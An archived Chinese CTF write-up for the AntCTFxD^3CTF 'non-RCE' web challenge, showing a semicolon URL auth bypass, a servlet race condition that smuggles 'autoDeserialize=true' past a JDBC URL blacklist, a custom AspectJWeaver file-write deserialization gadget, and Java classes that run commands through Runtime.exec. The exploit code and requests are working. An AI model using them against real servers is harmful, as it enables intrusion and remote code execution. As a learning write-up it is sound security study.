---
title: Servlet中的时间竞争及AspectJWeaver反序列化Gadget构造[non-RCE 题解]
author: meizjm3i
blog_name: 梅子酒の笔记本
blog_url: https://meizjm3i.github.io/
source_url: https://meizjm3i.github.io/2021/03/07/Servlet%E4%B8%AD%E7%9A%84%E6%97%B6%E9%97%B4%E7%AB%9E%E4%BA%89%E4%BB%A5%E5%8F%8AAsjpectJWeaver%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96Gadget%E6%9E%84%E9%80%A0-AntCTFxD-3CTF-non-RCE%E9%A2%98%E8%A7%A3
published_at: '2021-03-07'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 今年的D3CTF和蚂蚁一起合作举办，也就是现在的AntCTFxD^3CTF，算起来也算是从HCTF、D3CTF以及AntCTFxD^3CTF这个过程都完整参与了一遍。比赛于上周末结束。其中non-RCE这个题目来自于我之前所在的非攻实验室，出题人是orich和幻猫，题目质量还是不错的，因此写了这篇分析。
  这个题目主要涉...
license: 版权归原作者所有
content_hash: sha256:cf71e568ea15da5e9e552ff029a8c168782284536842fb85a199dee95094dddc
---

> **原文标题**：Servlet中的时间竞争及AspectJWeaver反序列化Gadget构造[non-RCE 题解]
> **作者 / 博客**：meizjm3i（[梅子酒の笔记本](https://meizjm3i.github.io/)）
> **原文链接**：<https://meizjm3i.github.io/2021/03/07/Servlet%E4%B8%AD%E7%9A%84%E6%97%B6%E9%97%B4%E7%AB%9E%E4%BA%89%E4%BB%A5%E5%8F%8AAsjpectJWeaver%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96Gadget%E6%9E%84%E9%80%A0-AntCTFxD-3CTF-non-RCE%E9%A2%98%E8%A7%A3>
> **发布日期**：2021-03-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

今年的D3CTF和蚂蚁一起合作举办，也就是现在的`AntCTFxD^3CTF`，算起来也算是从HCTF、D3CTF以及`AntCTFxD^3CTF`这个过程都完整参与了一遍。比赛于上周末结束。其中non-RCE这个题目来自于我之前所在的非攻实验室，出题人是orich和幻猫，题目质量还是不错的，因此写了这篇分析。

这个题目主要涉及到的点有三个，分别为：

1. 鉴权绕过
2. Servlet时间竞争绕过黑名单
3. AspectJWeaver反序列化Gadget构造

这一篇文章就主要针对这三个点进行分析。

## 鉴权绕过

在这个题目中设计了几个Filter，这里只说下涉及到的两个：

1. AntiUrlAttackFilter
2. LoginFilter

当我们需要访问`/admin/*`格式的地址时，会触发LoginFilter要求我们密码，然而密码无从知晓。

而AntiUrlAttackFilter这个过滤器对所有url生效，并且里面进行了对url的处理：

```java
@Override
public void doFilter(ServletRequest servletRequest, ServletResponse servletResponse, FilterChain filterChain)
            throws IOException, ServletException {
    HttpServletRequest req = (HttpServletRequest) servletRequest;
    HttpServletResponse res = (HttpServletResponse) servletResponse;
    String url = req.getRequestURI();

    if (...) {
       ...
    } else if (url.contains(";")) {
        String filteredUrl = url.replaceAll(";", "");
        req.getRequestDispatcher(filteredUrl).forward(servletRequest, servletResponse);
    } else {
        filterChain.doFilter(servletRequest, servletResponse);
    }
}
```

因此对于`/;admin/importData`格式的请求，AntiUrlAttackFilter会对其处理变为`/admin/importData`并重新进行路由，鉴权也就被绕过了。

## Servlet时间竞争

在该题目中，攻击的入手点在于AdminServlet下的`doGet()`，我们需要传入一个jdbc url，服务端会对该jdbc url使用com.mysql.jdbc.Driver发起连接。同时，会对该jdbc url进行黑名单检查，当其中出现`%`或`autoDeserialize`时则会进行拦截：

```java
protected void doGet(HttpServletRequest req, HttpServletResponse resp)
            throws ServletException, IOException {
    ...
    // 从GET参数取值
    String databaseType = req.getParameter("databaseType");
    String jdbcUrl = req.getParameter("jdbcUrl");
    // 黑名单检查
    if (!BlackListChecker.check(jdbcUrl)) {
        System.out.println("detect attacking!");
        resp.sendError(HttpServletResponse.SC_BAD_REQUEST, "The jdbc url contains illegal character!");
        return;
    }
    ...
        // 链接jdbc url
        DriverManager.setLoginTimeout(5);
        Class.forName("com.mysql.jdbc.Driver");
        DriverManager.getConnection(jdbcUrl);
        outputResponse(resp, "ok");
    ...
}
```

在BlackHat2019上有一个关于Mysql反序列化攻击的议题，这种攻击方式需要通过jdbc url设置`autoDeserialize=true`以及对应的interceptor用于触发反序列化，具体细节不做阐述。

接着便会遇到一个矛盾：

1. 需要通过设置`autoDeserialize=true`来开启反序列化
2. 黑名单不允许`autoDeserialize`的出现

此时便可以借助Servlet的时间竞争缺陷进行绕过。

Servlet的生命周期交给容器进行管理，容器在加载Servlet时进行实例化，常见的Tomcat、Jboss、WebLogic这些都是Web容器，而在这个题目中则使用的是Tomcat。Servlet的生命周期通过`javax.servlet.Servlet`接口中的`init()`、`service()`、`destory()`进行表示。

当Servlet初始化完成后，便能对相应的请求进行处理。当一个Servlet收到对应的请求时，会调用`service()`方法，并将对应的方法和请求参数传递至对应的方法。比如`doGet()`、`doPost()`。此时需要注意的是，JSP/Servlet容器默认使用单实例多线程的方式处理多个请求，即在客户端第一次请求Servlet时，实例化只会进行一次，当第二个用户请求该Servlet时，则会继续使用这个已实例化的Servlet。

因此尽管每次执行都会发生在不同的线程，但是容器中只有一个Servlet实例，如果Servlet实例内部的某个实例属性的内容会被多个线程访问并修改，就有可能导致时间竞争问题。

再来看变量`jdbcUrl`，我们可以发现它并不是实例变量又或是静态变量，那么是不是意味着并不存在时间竞争的问题呢。`jdbcUrl`会传入`BlackListChecker.check()`，而在这个函数中会通过`BlackListChecker.setToBeChecked()`将`jdbcUrl`变量的值赋予至实例变量`this.toBeChecked`。

因此需要思考的就是，作为Servlet内调用的类，`BlackListChecker`是否也会面临时间竞争的问题。答案是肯定的。

由于`BlackListChecker`也拥有实例变量并进行了赋值，并且实际进行了实例化，此时它的实例变量会与`AdminServlet`的实例变量一起分配至Java堆上，这同样是所有线程共享的。因此当只有一个实例时，不仅是`AdminServlet`的实例变量会遇到时间竞争的问题，`BlackListChecker`也同样遇到了这个问题。

此时就需要对`jdbcUrl`进行时间竞争，使用两个不同的值，一个是不触发黑名单的，一个是触发黑名单的:

```
GET /;admin/importData?jdbcUrl=jdbc%3amysql%3a%2f%2f0.0.0.0%3a3306%2fmysql%3fcharacterEncoding%3dutf8%26useUnicode%3dtrue%26useSSL%3dfalse&databaseType=mysql&a=§1§ HTTP/1.1

GET /;admin/importData?jdbcUrl=jdbc%3amysql%3a%2f%2f0.0.0.0%3a3306%2fmysql%3fcharacterEncoding%3dutf8%26useUnicode%3dtrue%26useSSL%3dfalse%26statementInterceptors%3dcom.mysql.jdbc.interceptors.ServerStatusDiffInterceptor%26autoDeserialize%3dtrue%26user%3dyso_Jdk7u21_touch%20/tmp/aaa&databaseType=mysql&a=§1§ HTTP/1.1
```

## AspectJWeaver反序列化Gadget构造

在二月份的时候，ysoserialize更新了一条新的反序列化Gadget：[AspectJWeaver](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/AspectJWeaver.java)，从代码里可以看到其构造方式。

在ysoserial中，AspectJWeaver的反序列化Gadget构造中部分是依赖于CommonsCollections的，但是在这个环境中并没有CommonsCollections的依赖，因此需要修改其构造过程。题目提供了一个名为DataMap的类，这个类可以提供构造Gadget的功能，接下来就需要理解ysoserial的构造过程并修改。

AspectJWeaver在ysoserialize的主要调用链如下：

```
HashSet.readObject()
    HashMap.put()
        HashMap.hash()
            TiedMapEntry.hashCode()
                TiedMapEntry.getValue()
                    LazyMap.get()
                        SimpleCache$StorableCachingMap.put()
                            SimpleCache$StorableCachingMap.writeToPath()
                                FileOutputStream.write()
```

我们可以发现从`HashMap.hash()`之后到`SimpleCache$StorableCachingMap.put()`之前都是根据CommonsCollections进行构建的，因此需要修改的就是这一部分。从`HashMap.hash()`的调用开始，下一级调用为`hashCode()`的调用有`DataMap$Entry.hashCode()`：

```java
public int hashCode() {
    return DataMap.hash(this.getKey()) ^ DataMap.hash(this.getValue());
}
```

接着调用`this.getValue()`，这一层调用会进到`DataMap.get()`，其中主要有`this.values.get()`、`this.wrapperMap.get()`、和`this.values.put()`，但是`get()`无法找到符合条件的函数实现，因此再看`put()`，`put()`的传参为:

```java
this.values.put(key, v);
```

其中`key`来自于`DataMap.get(Object key)`，v来自于`v = this.wrapperMap.get(key);`，所以可以将`this.wrapperMap`构造为一个HashMap用于存储文件内容和文件名，而`this.values`则为`SimpleCache$StorableCachingMap`，因此可以构造出这一部分：

```java
Constructor aspectjConstructor = Reflections.getFirstCtor("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
Reflections.setAccessible(aspectjConstructor);
Object simpleCache = aspectjConstructor.newInstance(".",12);
HashMap wrapperMap = new HashMap();
wrapperMap.put(filename,content);
DataMap dataMap = new DataMap(wrapperMap,(Map)simpleCache);
```

此时整个调用链便已经完整了：

```
HashSet.readObject()
    HashMap.put()
        HashMap.hash()
            DataMap$Entry.hashcode
                DataMap$Entry.getValue()
                    DataMap.get()
                        SimpleCache$StorableCachingMap.put()
                            SimpleCache$StorableCachingMap.writeToPath()
                                FileOutputStream.write()
```

接着构造`DataMap$Entry`，主要是对内部类的实例化时指明Outer Class以及`this.key`为文件名。剩余部分则直接照搬ysoserial的部分即可。

完整的构造如下：

```java
package ysoserial.payloads;

import clojure.lang.Cons;
import org.apache.commons.codec.binary.Base64;
import checker.DataMap;
import ysoserial.payloads.annotation.Dependencies;
import ysoserial.payloads.annotation.PayloadTest;
import ysoserial.payloads.util.PayloadRunner;
import ysoserial.payloads.util.Reflections;

import java.io.Serializable;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

/*
Gadget chain:
HashSet.readObject()
    HashMap.put()
        HashMap.hash()
            DataMap$Entry.hashcode
                DataMap$Entry.getValue()
                    DataMap.get()
                        SimpleCache$StorableCachingMap.put()
                            SimpleCache$StorableCachingMap.writeToPath()
                                FileOutputStream.write()
*/
@PayloadTest(skip="non RCE")
@SuppressWarnings({"rawtypes", "unchecked"})
@Dependencies({"org.aspectj:aspectjweaver:1.9.2"})
@Authors({Authors.MEIZJ})
public class AspectJWeaverSingle implements ObjectPayload<Serializable> {

    public Serializable getObject(final String command) throws Exception {
        int sep = command.lastIndexOf(';');
        if ( sep < 0 ) {
            throw new IllegalArgumentException("Command format is: <filename>:<base64 Object>");
        }
        String[] parts = command.split(";");
        String filename = parts[0];
        byte[] content = Base64.decodeBase64(parts[1]);
        Constructor aspectjConstructor = Reflections.getFirstCtor("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Reflections.setAccessible(aspectjConstructor);
        Object simpleCache = aspectjConstructor.newInstance(".",12);

        HashMap wrapperMap = new HashMap();
        wrapperMap.put(filename,content);
        DataMap dataMap = new DataMap(wrapperMap,(Map)simpleCache);

        Constructor dataMapEntryConstructor = Reflections.getFirstCtor("checker.DataMap$Entry");
        Reflections.setAccessible(dataMapEntryConstructor);
        Object dataMapEntry = dataMapEntryConstructor.newInstance(dataMap,filename);

        HashSet map = new HashSet(1);
        map.add("foo");
        Field f = null;
        try {
            f = HashSet.class.getDeclaredField("map");
        } catch (NoSuchFieldException e) {
            f = HashSet.class.getDeclaredField("backingMap");
        }

        Reflections.setAccessible(f);
        HashMap innimpl = (HashMap) f.get(map);
        Field f2 = null;
        try {
            f2 = HashMap.class.getDeclaredField("table");
        } catch (NoSuchFieldException e) {
            f2 = HashMap.class.getDeclaredField("elementData");
        }

        Reflections.setAccessible(f2);
        Object[] array = (Object[]) f2.get(innimpl);

        Object node = array[0];
        if(node == null){
            node = array[1];
        }

        Field keyField = null;
        try{
            keyField = node.getClass().getDeclaredField("key");
        }catch(Exception e){
            keyField = Class.forName("java.util.MapEntry").getDeclaredField("key");
        }
        Reflections.setAccessible(keyField);
        keyField.set(node, dataMapEntry);

        return map;
    }

    public static void main(String[] args) throws Exception {
        args = new String[]{"ahi.txt;YWhpaGloaQ=="};
        PayloadRunner.run(AspectJWeaver.class, args);
    }
}
```

## 命令执行

在成功写入文件后，需要进行执行命令。这里有两种方法：

1. 反序列化执行命令
2. interceptor加载 - 来自LFY

反序列化执行命令先通过AspectJWeaver向服务器上写入恶意的类，该类中重新实现一个readObject方法，再通过MySQL的反序列化加载该类，执行readObject实现RCE。

```java
// 先入至服务器
package servlet;
import java.io.IOException;
import java.io.Serializable;
import java.io.ObjectInputStream;
public class ant implements Serializable{
    public String a;
    public ant(){
        a = "a";
    }
    private void writeObject(ObjectInputStream oin) throws IOException, ClassNotFoundException {
        oin.defaultReadObject();
    }
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
        Runtime.getRuntime().exec("touch /tmp/ant-ctf");
    }
}

// 将MySQL返回的序列化数据替换为ant.obj
package servlet;
import java.io.IOException;
import java.io.Serializable;
import java.io.ObjectInputStream;
public class ant implements Serializable{
    public String a;
    public ant(){
        a = "a";
    }
    private void writeObject(ObjectInputStream oin) throws IOException, ClassNotFoundException {
        oin.defaultReadObject();
    }
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
        Runtime.getRuntime().exec("touch /tmp/ant-ctf");
    }
}
```

另一种是实现一个继承了interceptor接口的恶意类，再通过interceptor自动执行特定函数这个特点进行RCE。此时指定`statementInterceptors=servlet.antInterceptor`即可。

```java
package servlet;
import com.mysql.jdbc.Connection;
import com.mysql.jdbc.ResultSetInternalMethods;
import com.mysql.jdbc.Statement;
import com.mysql.jdbc.StatementInterceptor;

import java.io.IOException;
import java.sql.SQLException;
import java.util.Properties;

public class antInterceptor implements  StatementInterceptor{

    @Override
    public void init(Connection connection, Properties properties) throws SQLException {

    }

    @Override
    public ResultSetInternalMethods preProcess(String s, Statement statement, Connection connection) throws SQLException {
        return null;
    }

    @Override
    public ResultSetInternalMethods postProcess(String s, Statement statement, ResultSetInternalMethods resultSetInternalMethods, Connection connection) throws SQLException {
        try {
            Runtime.getRuntime().exec("touch /tmp/ant-ctf2");
        } catch (IOException e) {
            e.printStackTrace();
        }
        return null;
    }

    @Override
    public boolean executeTopLevelOnly() {
        return false;
    }

    @Override
    public void destroy() {

    }
}
```
